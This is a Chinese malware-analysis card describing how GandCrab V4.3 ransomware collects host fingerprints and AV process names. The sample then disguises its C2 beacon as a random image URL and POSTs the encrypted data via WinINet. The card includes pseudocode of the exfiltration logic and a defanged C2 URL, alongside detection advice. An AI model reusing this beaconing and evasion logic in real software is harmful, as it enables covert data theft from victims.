---
id: code-analysis-reverse-windows-gandcrab43-host-fingerprint-random-image-url-wininet-post
title: GandCrab V4.3 主机指纹与伪装图片上线：采集用户名/主机名/磁盘/AV 进程拼成 query，MSVC rand LCG 从词表随机拼出 /data/tmp/zuamzuda.gif 式 URL，WinINet multipart POST 上报 id=39&sub_id=482&version=4.3&action=call
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: host-fingerprint-random-image-url-wininet-multipart-post
tags:
- windows
- malware-analysis
- c2
- wininet
- http-post
- fingerprint
- url-randomization
- evasion
- gandcrab
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1435
  verified_at: '2026-12-20T19:00:39+08:00'
  notes: 已对照原文与图 30-43 核对：指纹字段（pc_user=panda、pc_name、pc_group、av、pc_lang、pc_keyb、os_major、os_bit、ransom_id、hdd、&id=39&sub_id=482、hey ahnlab 字符串、&version=4.3&action=call）、14 个 AV 进程名、4 张词表、MSVC LCG（0x343FD/0x269EC3/sar 0x10；路径段 img 39 and 0x7FFF、子目录 and 7、音节 and 0xF、扩展 and 3）、wsprintfW %s/%s/%s/%s.%s 与 HttpSendRequestW multipart（img 43）均一致；修正：示例 C2 域名/URL 已去活为 hxxp＋[.] 形式，路径段掩码按图更正为 0x7FFF；未复现
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-gandcrab43-host-fingerprint-random-image-url-wininet-post/
draft: false
kb_aliases:
- 伪装图片 URL 上线
- 随机路径词表 URL
- 语法音节随机文件名
- WinINet HttpSendRequestW POST
- multipart/form-data 上报
- 主机指纹采集
- pc_user=...&action=call
- 恶意 URL 随机化
---

## 一句话结论

GandCrab V4.3 在加密前先收集主机指纹（用户名、主机名、工作组、语言、键盘、OS、CPU、磁盘类型/空间、AV 进程列表），拼成 `pc_user=...&...&id=39&sub_id=482&version=4.3&action=call` 的 query 并加密，然后用 MSVC rand 同款 LCG 从词表随机拼出一个「看起来像图片」的 URL（域名 + 7 词路径 + 8 词子目录 + 16 音节拼出的文件名 + 4 种图片扩展名，示例 `hxxp://www.billerimpex[.]com/data/tmp/zuamzuda.gif`，IOC 已去活），经 WinINet HttpSendRequestW 以 `Content-Type: multipart/form-data` POST 出去。

## 原理

- **指纹采集（img 30-33）**：GetUserNameW、GetComputerNameW；GetDriveTypeW 只取 `type > 2 && type != 5` 的固定盘并用 GetDiskFreeSpaceW 以 `%I64u/` 拼容量；CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS) 遍历进程与 14 个安全软件进程名（AVP.EXE、ekrn.exe、avgnt.exe、ashDisp.exe、NortonAntiBot.exe、Mcshield.exe、avengine.exe、cmdagent.exe、smc.exe、persfw.exe、pccpfw.exe、fsguiexe.exe、cfp.exe、msmpeng.exe）lstrcmpiW 比对。
- **拼接字段（img 32/34/36）**：内存里可见 `pc_user=panda`、`pc_name=PANDA-PC`、`pc_group=WORKGROUP`、`av=446601528Intel(R) Core(TM) i7-7700K CPU @ 4.20GHz`、`pc_lang=zh-CN`、`pc_keyb=0`、`os_major=Windows 7 Professional`、`os_bit=x86`、`ransom_id=4cccd561a9e9938`、`hdd=C:FIXED_43850395648/18262208512,D:FIXED_...`、`winword.exe`、`ip` 等键值；末尾 lstrcatW 追加 `&id=` `39` `&sub_id=` `482`、一段指向 "hey ahnlab, score - 1:1. 0day exploit f..." 的字符串、`&version=` `4.3`、`&action=call`。
- **加密（img 35/43）**：拼好的 query 被加密后内存变为随机字节；img 43 的栈上可见 Base64 形态的 `wfKD6iudumBkmpl8IrR4U7axFFar0X/tzzw0r...` 作为 POST 体。
- **随机图片 URL（img 37-42）**：`wsprintfW("%s/%s/%s/%s.%s")` 依次填 域名 / 路径词 / 子目录词 / 文件名 / 扩展名：
  - 路径词（7）：wp-content、static、content、includes、data、uploads、news
  - 子目录词（8）：images、pictures、image、graphic、assets、pics、imgs、tmp
  - 文件名音节（16）：im、de、ka、ke、am、es、so、fu、se、da、he、ru、me、mo、th、zu（取若干拼接，示例 zu+am+zu+da）
  - 扩展名（4）：jpg、png、gif、bmp
  - 选词用 MSVC rand 同款 LCG：`imul eax, dword ptr ds:[esi], 0x343FD; add eax, 0x269EC3; sar eax, 0x10`，再 `and eax, 0x7FFF`（路径词段，img 39）、`and eax, 7`（子目录，img 40）、`and eax, 0xF`（音节，img 41）、`and eax, 3`（扩展名，img 42）。
- **POST（img 43）**：wininet.HttpSendRequestW，`Content-Type: multipart/form-data`，路径 `data/tmp/zuamzuda.gif`；域名列表在样本内（截图示例 www.billerimpex[.]com，已去活），原文未给完整列表。

## 触发条件

- 样本运行后、加密开始前上线：先做 CIS 门控与互斥体，再采集指纹、拼 URL、POST；
- 需要能解析域名并出网（原文在中文 Windows 7 环境、联网状态下调试）；
- URL 的 4 段随机部分由进程内 LCG 种子决定，同一环境可复现同一 URL 形态。

## 利用步骤

1. 在 GetUserNameW / GetComputerNameW / GetDiskFreeSpaceW 下断，记下各字段值（含 hdd 的 `C:FIXED_<total>/<free>` 形态）。
2. 在 CreateToolhelp32Snapshot 与 lstrcmpiW 比较循环处下断，对照 14 个 AV 进程名。
3. 在 lstrcatW 拼 query 处 dump 完整字符串：`pc_user=...&pc_name=...&...&id=39&sub_id=482&...&version=4.3&action=call`，注意中间的 "hey ahnlab, score - 1:1. 0day exploit f..." 串。
4. 在 LCG 循环（0x343FD / 0x269EC3 / sar 0x10）下断，看取模 7/0xF/3 选词；dump 4 张词表。
5. 在 wsprintfW("%s/%s/%s/%s.%s") 下断，读出拼出的 URL（示例 hxxp://www.billerimpex[.]com/data/tmp/zuamzuda.gif）。
6. 在 wininet.HttpSendRequestW 下断，看 `Content-Type: multipart/form-data`、URL 路径与 POST 体（加密/编码后的指纹 query）。

## PoC

无 PoC（原文为反汇编截图）。逻辑伪代码：

```
q = "pc_user=" + user + "&pc_name=" + name + "&pc_group=" + group + "&av=" + cpu
  + "&pc_lang=" + lang + "&pc_keyb=" + kb + "&os_major=" + os + "&os_bit=" + bit
  + "&ransom_id=" + rid + "&hdd=" + hdd + "&id=39&sub_id=482"
  + "hey ahnlab, score - 1:1. 0day exploit f..." + "&version=4.3&action=call";
body = encrypt(q);
url = domain
    + "/" + pick(["wp-content","static","content","includes","data","uploads","news"])   // img 39: and 0x7FFF, 7 words
    + "/" + pick(["images","pictures","image","graphic","assets","pics","imgs","tmp"])   // img 40: and 7
    + "/" + concat(pick(["im","de","ka","ke","am","es","so","fu","se","da","he","ru","me","mo","th","zu"])) // and 0xF
    + "." + pick(["jpg","png","gif","bmp"]);                                             // and 3
HttpSendRequestW(hReq, "Content-Type: multipart/form-data", -1, body, len(body));
// pick(): state = state*0x343FD + 0x269EC3; idx = (state >> 16) & mask
```

## 变体与关联

- 同一样本其余卡：[[code-analysis-reverse-unpacking-shellcode-hash-api-mem-pe-rebuild-atexit-oep]]、[[code-analysis-reverse-obfuscation-call5-add-esp-jnz-jz-pop-jmp-eax-junk]]、[[code-analysis-reverse-anti-debug-preload-uilanguage-cis-gate-skip-encrypt-selfdelete]]、[[code-analysis-reverse-windows-gandcrab43-rsa-key-registry-gandrab-key-krab-ransom-lock]]、[[code-analysis-reverse-windows-gandcrab43-kill-list-mutex-wmic-shadow-avdriver-ioctl]]。
- 变体：把路径/文件名换成随机 HEX 或 base64 段；用 `rand()%N` 替代 LCG+掩码；扩展名换成 .php/.asp 等；域名走 DGA 或硬编码列表轮询。
- 边界：域名列表与 POST 体加密算法原文未展开；示例 URL 与 `pc_user=panda` 等值来自截图中的调试环境，不是通用常量。

## 检测与防御

- 检测：非浏览器进程（无浏览器模块）经 WinINet 发 POST；URI 是 2 级常见建站目录词（wp-content/static/data/uploads 与 images/pics/tmp 等组合）+ 随机小写字母文件名 + 图片扩展名，但 `Content-Type: multipart/form-data`、响应不是图片；同一进程短时间内多次不同随机路径请求。
- 主机：监控读取 AV 进程列表（CreateToolhelp32Snapshot + 大量安全软件进程名比较）与拼 `pc_user=`/`action=call` 特征串；监控 GetDiskFreeSpaceW 后紧跟网络请求。
- 网络：出口封禁原文示例 IOC（www.billerimpex[.]com，已去活）及历史 GandCrab C2 域名/ .onion 地址；对「图片 URL 但 POST multipart」打点。
- 防御：限制非浏览器进程出网；启用基于 SNI/域名的出口策略；对勒索前置的指纹上报行为做 EDR 关联告警。
